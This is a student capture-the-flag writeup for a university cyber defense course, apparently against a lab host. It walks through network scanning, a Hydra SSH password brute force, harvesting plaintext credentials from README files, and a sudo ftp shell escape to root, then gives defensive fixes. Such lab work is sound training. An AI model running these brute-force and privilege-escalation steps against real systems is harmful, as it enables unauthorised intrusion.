# FirstBlood — CTF Writeup

**Course:** Cyber Defense I — Arkansas Tech University
**Target:** `firstblood.moody.csec.atu.edu` (192.168.1.142)
**Result:** Root access obtained. Flag captured.

> **AI disclosure:** AI was used during this engagement to help interpret tool
> output (e.g. Nikto results) and to generate candidate Hydra syntax, which was
> then reviewed and selected manually. AI was also used to help organize this
> writeup from raw notes. All commands below were run and verified by me.

---

## Executive Summary

This engagement found that the target host exposed a remote access service
(SSH on a non-default port) that was vulnerable to automated password
guessing. Once inside, weak file permissions and an overly broad `sudo` rule
allowed escalation through three accounts to full root access. An attacker
with this level of access could read, modify, or exfiltrate any data on the
host.

**Risk: High** — full system compromise achieved, starting from a guessable
SSH credential.

---

## Recon

**Step 1 — Host discovery**

```bash
sudo arp-scan 192.168.1.0-192.168.1.250
```

Scans the local subnet and maps IPs to MAC addresses. Result: host
`192.168.1.142` responded.

**Step 2–4 — Web enumeration**

Browsed to `http://192.168.1.142`. The page is a guided CTF landing page that
instructs the following:

1. View page source (`Ctrl+U`) → reveals an HTML comment pointing to
   `/rambo.html`.
2. Visit `/rambo.html` → this page tells you to run a full port scan and
   Nikto against the web port.

**Why this matters:** the HTML comment is leftover developer content — exactly
the kind of thing a real recon step (viewing source) is meant to catch.

**Step 5 — Full port scan**

```bash
nmap -p- 192.168.1.142
```

A full scan (all 65535 ports) is run here specifically because a default Nmap
scan only checks the top ~1000 ports and would have missed the result below.

Result:

| Port | State | Service |
|------|-------|---------|
| 80/tcp | open | http |
| 60022/tcp | open | unknown |

**Step 6 — Service confirmation**

Port `60022` showed as "unknown" in the scan — Nmap did not confirm what was
listening there. Treating "port number looks like SSH" as proof would be a
mistake; the only solid confirmation was that attempting to connect to it on
that port returned an SSH banner/prompt, confirmed in the Hydra output below
("[INFO] Successful, password authentication is supported by ssh://...").

**Step 7 — Nikto scan**

```bash
nikto -h http://192.168.1.142
```

Used to check the web server for known issues. Result: mostly missing
security headers, plus confirmation the server runs `nginx/1.14.0 (Ubuntu)`.
No direct exploit path came from this — it was mainly a sanity check that
nothing else obvious was exposed on port 80.

---

## Foothold — SSH brute force

**Step 8 — Credential attack**

```bash
hydra -l johnny -P words.txt -v 192.168.1.142 ssh -s 60022 -t 4
```

| Flag | Meaning |
|------|---------|
| `-l johnny` | single known username to test |
| `-P words.txt` | password wordlist to try |
| `-v` | verbose output |
| `ssh -s 60022` | target protocol and non-default port |
| `-t 4` | 4 parallel tasks |

**Where "johnny" came from:** the username was not guessed blindly — it
appeared as a directory/account reference on the web host during
enumeration (`johnnyrambo` listed in `/var/www/html`), which is why it was
the first username tested.

Result: valid credentials found — `johnny` / `Vietnam`.

**Step 9 — Login**

```bash
ssh -p 60022 johnny@192.168.1.142
```

Confirms both that port 60022 is SSH and that the cracked credential works.

---

## Privilege Escalation Chain

This is the core of the engagement: **johnny → blood → sly → root**, each
step unlocked by a file a previous user could read.

### johnny → blood

```bash
cat README.txt
cat /etc/nginx/sites-enabled/default | grep -v "#"
```

`johnny`'s home directory contained a README pointing to the Nginx config.
Reading the config revealed the web root (`/var/www/html`) — **this
confirms where files are served from, nothing more; it is not a privilege
indicator by itself.**

```bash
cd /var/www/html
ls
cat README.txt
find / -type f -readable 2>/dev/null | grep README.txt
cat /opt/README.txt
```

The web root README pointed to a technique for finding other readable files
on the system. That search turned up `/opt/README.txt`, which contained the
next credential:

```
username: blood
password: HackThePlanet2020!!
```

```bash
su - blood
```

### blood → sly (credential found, access not yet proven)

```bash
cat README.txt      # in blood's home
cd /home
ls                   # shows: blood  firstblood  johnny  sly
cd sly
ls
cat README_FIRST.txt
```

`sly`'s directory could be entered, but `README.txt` inside it could **not**
be read directly — permission denied. This is an important distinction:
**being able to `cd` into a directory does not mean you can read every file
in it.** `README_FIRST.txt` explained the next move: check what commands
`blood` is allowed to run as another user.

```bash
sudo -l
```

Result: `blood` may run `/bin/cat /home/sly/README.txt` as `sly`, without a
password.

```bash
sudo -u sly /bin/cat /home/sly/README.txt
```

This runs the one allowed command *as sly*, bypassing the need for `sly`'s
own password just to read that one file. The file contained:

```
password: SylvesterStalone
hint: check https://gtfobins.github.io/
```

### sly → root

```bash
su - sly          # authenticate as sly directly using the found password
sudo -l            # check sly's own sudo rights
```

Result: `sly` has passwordless `sudo` rights over `/usr/bin/ftp` (`(ALL)
NOPASSWD: /usr/bin/ftp`).

**Why this matters:** the vulnerability isn't that FTP exists — it's that
`sly` can run FTP *as root* via `sudo`, and FTP has a built-in shell-escape
command. That combination is what GTFOBins documents.

```bash
sudo /usr/bin/ftp
ftp> !/bin/sh
```

The `!` command inside the FTP client drops to a shell — and since FTP was
launched via `sudo`, that shell inherits root privileges.

```bash
# cd /root
# ls
# cat README.txt
```

Root shell confirmed. Flag captured.

---

## Key Lessons

| Mistake (first attempt) | Correction |
|---|---|
| Wrote "I used Nmap" / "I used cat" | Record the **exact command**, flags, and target every time — needed for reproducibility |
| Assumed port 60022 = SSH from the number alone | Confirm services through an actual connection attempt or service-detection scan |
| Combined multiple discoveries into one step | Split steps where a new result changes the next decision |
| Said `root /var/www/html` implied root access | Nginx's `root` directive means *web file path*, not system privilege |
| Jumped straight to "escalate to root" as the next step after finding a password | State what the credential *proves* first (that it works), then what it *enables* |

## Fix / Defensive Recommendations

If this were a real environment, the fixes are:

- **SSH:** disable password auth; use key-based auth only, and enforce
  account lockout / rate limiting against brute force.
- **File permissions:** credentials should never sit in a plaintext,
  world-readable README. Rotate any exposed passwords immediately.
- **sudo rules:** avoid blanket `NOPASSWD` grants on binaries with
  known shell-escape behavior (see GTFOBins) — if `ftp` access is required,
  restrict it or use a wrapper that can't spawn a shell.
- **Principle of least privilege:** no account in this chain needed the
  access it had to do its actual job.

---

## Skill Check

Before you write the next writeup, answer this yourself:

> In the `sly → root` step, what specifically made the FTP shell-escape
> run *as root* instead of as `sly`?

(Answer: it was launched via `sudo`, so the shell it spawned inherited
root's privileges — the escape itself doesn't grant root, the `sudo`
context does.)
